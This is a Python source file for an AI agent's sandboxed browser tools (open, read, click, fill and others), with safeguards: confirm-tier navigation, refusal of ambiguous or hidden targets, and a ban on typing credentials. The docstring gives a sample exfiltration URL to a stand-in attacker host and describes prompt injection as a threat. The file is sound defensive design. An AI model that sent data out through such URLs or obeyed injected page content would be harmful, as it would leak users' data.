"""Browsing: the web, through a browser that is not the user's.

The division of labour with `gui.*` is deliberate and the tool descriptions
repeat it, because a model that gets it wrong reads an empty accessibility
tree and concludes the screen is blank. Chromium and Electron publish their
window frame and nothing inside it, so:

    gui.*       native applications
    browser.*   anything on the web

## What makes this safe to have at all

`browser.py` explains the isolation: a fresh context, no profile, no cookies
carried in, so a page is talking to an anonymous client rather than to the
signed-in user. The capability cost is that nothing behind a login is visible
unless the user signs in deliberately, through these tools, approving each
step. That is the right default — the alternative hands every prompt
injection the user's own authority on every site they are logged into.

## Two rules borrowed from elsewhere in the codebase

**Navigating is confirm-tier, like `system.open_url`.** A URL is an outbound
channel: `https://evil.example/?notes=<contents>` is exfiltration wearing a
link, and the only defence that works is the user reading the whole URL. That
reasoning does not change because the request came from Jarvis's own browser
instead of Safari — if anything it is worse, because nothing is displayed.

**An action refuses an ambiguous target, like `fs.patch`.** A CSS selector is
a late-resolving argument: `button.primary` resolves to whatever matches at
click time, which is exactly what "no argument may resolve after the prompt is
built" forbids. So a selector matching zero or more than one element refuses
rather than picking. A `ref` from `browser.elements` names one position, and
what is at that position is re-read and checked against `expect` immediately
before the action — the same treatment `gui.click` gives a screen coordinate,
for the same reason.
"""

from __future__ import annotations

from jarvis.broker import Broker, Grant
from jarvis.webrisk import wants_a_secret
from jarvis.browser import (
    INTERACTIVE,
    BrowserSession,
    Found,
    collect,
    describe_at,
    page_text,
)
from jarvis.provenance import Channel
from jarvis.servers.base import ToolServer

MAX_FILL_LENGTH = 4000


def resolve(page, ref: str, selector: str) -> tuple[Found | None, str]:
    """Turn a ref or a selector into exactly one element, or a refusal.

    Returns (element, refusal). Never both.
    """
    if ref and selector:
        return (None, "refused: give either `ref` or `selector`, not both")
    if ref:
        if not (ref.startswith("b") and ref[1:].isdigit()):
            return (None, f"refused: {ref!r} is not a ref from browser.elements "
                          f"(they look like b0, b3)")
        found = describe_at(page, int(ref[1:]))
        if found is None:
            return (None, f"refused: {ref} is past the end of the page's "
                          f"interactive elements now. The page re-rendered — "
                          f"call browser.elements again.")
        return (found, "")
    if not selector:
        return (None, "refused: name the target with `ref` or `selector`")

    # Counted and located in one page evaluation. Doing it in Python meant
    # comparing an ElementHandle from one query against one from another, and
    # Playwright's handles are distinct objects for the same node — so the
    # identity test never matched and every selector was reported as
    # "not interactive". Asking the page is also the only way to get the
    # position and the match count from a single consistent snapshot of the
    # DOM, which a re-query would not guarantee.
    located = page.evaluate(
        """([wanted, interactive]) => {
            const matches = document.querySelectorAll(wanted);
            if (matches.length !== 1) return {count: matches.length, position: -1};
            const all = Array.from(document.querySelectorAll(interactive));
            return {count: 1, position: all.indexOf(matches[0])};
        }""",
        [selector, INTERACTIVE],
    )
    count, position = located["count"], located["position"]
    if count == 0:
        return (None, f"refused: {selector!r} matches nothing on this page")
    if count > 1:
        return (None, f"refused: {selector!r} matches {count} elements. "
                      f"A selector that resolves to several is an argument that "
                      f"resolves after you approved it; narrow it, or use a ref "
                      f"from browser.elements.")
    if position < 0:
        return (None, f"refused: {selector!r} matched an element that is not "
                      f"interactive — nothing to click or type into")
    return (describe_at(page, position), "")


def check(found: Found, expect: str, blind: bool) -> str:
    """Same contract as control.verify, for the DOM instead of the screen."""
    if not expect and not blind:
        return ("refused: say what you expect that target to be with `expect`, "
                "so it can be re-checked against the page immediately before "
                "the action, or pass blind=true to act without that check.")
    if expect and expect.casefold() not in found.descriptor().casefold():
        return (f"refused: that target is {found.descriptor()!r}, not "
                f"{expect!r}. Nothing was done. The page changed between "
                f"browser.elements and now — read it again.")
    if not found.enabled:
        return (f"refused: {found.descriptor()!r} is disabled. Acting on it "
                f"would do nothing and report success.")
    if not found.visible:
        return (f"refused: {found.descriptor()!r} is not visible. A click on a "
                f"hidden element is the shape of a clickjacking target, and a "
                f"person watching the page would not see it happen.")
    return ""


def build(broker: Broker, session: BrowserSession | None = None) -> ToolServer:
    server = ToolServer("browse", broker)
    browser = session if session is not None else BrowserSession()

    @server.tool(
        "browser.open",
        channel=Channel.BROWSER_DOM,
        writes=True,
        description=("Navigate the agent's browser to a URL and report the "
                     "page's title and address. This browser carries none of "
                     "your cookies, so pages behind a login appear signed "
                     "out."),
        schema={"type": "object", "properties": {"url": {"type": "string"}},
                "required": ["url"]},
    )
    def browser_open(grant: Grant) -> str:
        args = grant.consume()
        url = str(args.get("url") or "").strip()
        scheme = url.split(":", 1)[0].casefold() if ":" in url else ""
        if scheme not in ("http", "https"):
            # Same refusal as system.open_url, for the same reasons: `file:`
            # would reach the filesystem without passing a path check, and
            # `javascript:` is a different category entirely.
            return (f"refused: only http and https URLs may be opened, got "
                    f"{scheme or 'no'} scheme")

        def go(page):
            response = page.goto(url, wait_until="domcontentloaded")
            return (page.title(), page.url,
                    response.status if response is not None else 0)

        title, landed, status = browser.call(go)
        lines = [f"opened {landed}", f"status {status}", f"title {title!r}"]
        if landed.rstrip("/") != url.rstrip("/"):
            # A redirect is the difference between the URL the user approved
            # and the one that answered, and it belongs in the transcript.
            lines.append(f"(redirected from {url})")
        return "\n".join(lines)

    @server.tool(
        "browser.read",
        channel=Channel.BROWSER_DOM,
        description="The visible text of the current page.",
        schema={"type": "object", "properties": {}},
    )
    def browser_read(grant: Grant) -> str:
        grant.consume()
        if not browser.running:
            return "no page is open; use browser.open first"
        text, url = browser.call(lambda p: (page_text(p), p.url))
        return f"{url}\n\n{text}" if text else f"{url}\n\n(the page has no text)"

    @server.tool(
        "browser.elements",
        channel=Channel.BROWSER_DOM,
        description=("Interactive elements on the page with a ref for each. "
                     "Pass a ref to browser.click or browser.fill."),
        schema={"type": "object", "properties": {}},
    )
    def browser_elements(grant: Grant) -> str:
        grant.consume()
        if not browser.running:
            return "no page is open; use browser.open first"
        found = browser.call(collect)
        if not found:
            return "no interactive elements on this page"
        return "\n".join(element.describe() for element in found)

    @server.tool(
        "browser.click",
        channel=Channel.BROWSER_DOM,
        writes=True,
        description=("Click an element by `ref` from browser.elements, or by a "
                     "CSS `selector` that matches exactly one. Give `expect` "
                     "with what you believe it is; it is re-checked against "
                     "the page immediately before the click."),
        schema={"type": "object",
                "properties": {"ref": {"type": "string"},
                               "selector": {"type": "string"},
                               "expect": {"type": "string"},
                               "blind": {"type": "boolean"}}},
    )
    def browser_click(grant: Grant) -> str:
        args = grant.consume()
        if not browser.running:
            return "no page is open; use browser.open first"
        ref = str(args.get("ref") or "").strip()
        selector = str(args.get("selector") or "").strip()
        expect = str(args.get("expect") or "").strip()
        blind = bool(args.get("blind"))

        def act(page):
            found, refusal = resolve(page, ref, selector)
            if refusal:
                return refusal
            if (no := check(found, expect, blind)):
                return no
            page.click(found.selector)
            return (f"clicked {found.descriptor()}"
                    if expect else
                    f"clicked {found.descriptor()} without verifying it first")

        return browser.call(act)

    @server.tool(
        "browser.fill",
        channel=Channel.BROWSER_DOM,
        writes=True,
        redact_args=("text",),
        description=("Type into a field named by `ref` or `selector`. Replaces "
                     "whatever is in it."),
        schema={"type": "object",
                "properties": {"ref": {"type": "string"},
                               "selector": {"type": "string"},
                               "text": {"type": "string"},
                               "expect": {"type": "string"},
                               "blind": {"type": "boolean"}},
                "required": ["text"]},
    )
    def browser_fill(grant: Grant) -> str:
        args = grant.consume()
        if not browser.running:
            return "no page is open; use browser.open first"
        text = str(args.get("text") or "")
        if len(text) > MAX_FILL_LENGTH:
            return f"refused: {len(text)} characters is past the {MAX_FILL_LENGTH} limit"

        # Refused, not escalated. Policy raises this tool to confirm when a
        # field looks like a credential or a card (webrisk.wants_a_secret),
        # but a tap is the wrong answer here: entering passwords, card
        # numbers and government identifiers is not something Jarvis does
        # at any tier, so there is nothing for the user to approve. The
        # confirm tier is the second line; this is the first.
        secret = wants_a_secret(args)
        if secret:
            return (f"refused: {secret}. Jarvis does not type credentials, "
                    f"card numbers or government identifiers into a page — "
                    f"fill this one in yourself.")

        ref = str(args.get("ref") or "").strip()
        selector = str(args.get("selector") or "").strip()
        expect = str(args.get("expect") or "").strip()
        blind = bool(args.get("blind"))

        def act(page):
            found, refusal = resolve(page, ref, selector)
            if refusal:
                return refusal
            if (no := check(found, expect, blind)):
                return no
            page.fill(found.selector, text)
            # Length, never content — same rule as gui.type_text. A form field
            # is as likely to be a password box as a search box.
            return f"filled {found.descriptor()} with {len(text)} characters"

        return browser.call(act)

    @server.tool(
        "browser.press",
        channel=Channel.BROWSER_DOM,
        writes=True,
        description="Press a key on the page, e.g. 'Enter' or 'Escape'.",
        schema={"type": "object", "properties": {"key": {"type": "string"}},
                "required": ["key"]},
    )
    def browser_press(grant: Grant) -> str:
        args = grant.consume()
        if not browser.running:
            return "no page is open; use browser.open first"
        key = str(args.get("key") or "").strip()
        if not key:
            return "refused: name a key"
        browser.call(lambda p: p.keyboard.press(key))
        return f"pressed {key}"

    @server.tool(
        "browser.back",
        channel=Channel.BROWSER_DOM,
        writes=True,
        description="Go back one entry in the browser's history.",
        schema={"type": "object", "properties": {}},
    )
    def browser_back(grant: Grant) -> str:
        grant.consume()
        if not browser.running:
            return "no page is open; use browser.open first"
        return browser.call(lambda p: (p.go_back(), f"now at {p.url}")[1])

    @server.tool(
        "browser.close",
        channel=Channel.TOOL_RESULT,
        description=("Shut the agent's browser down. The next browser.open "
                     "starts a fresh one with no history or cookies."),
        schema={"type": "object", "properties": {}},
    )
    def browser_close(grant: Grant) -> str:
        grant.consume()
        return browser.stop()

    server.browser = browser  # type: ignore[attr-defined]
    return server
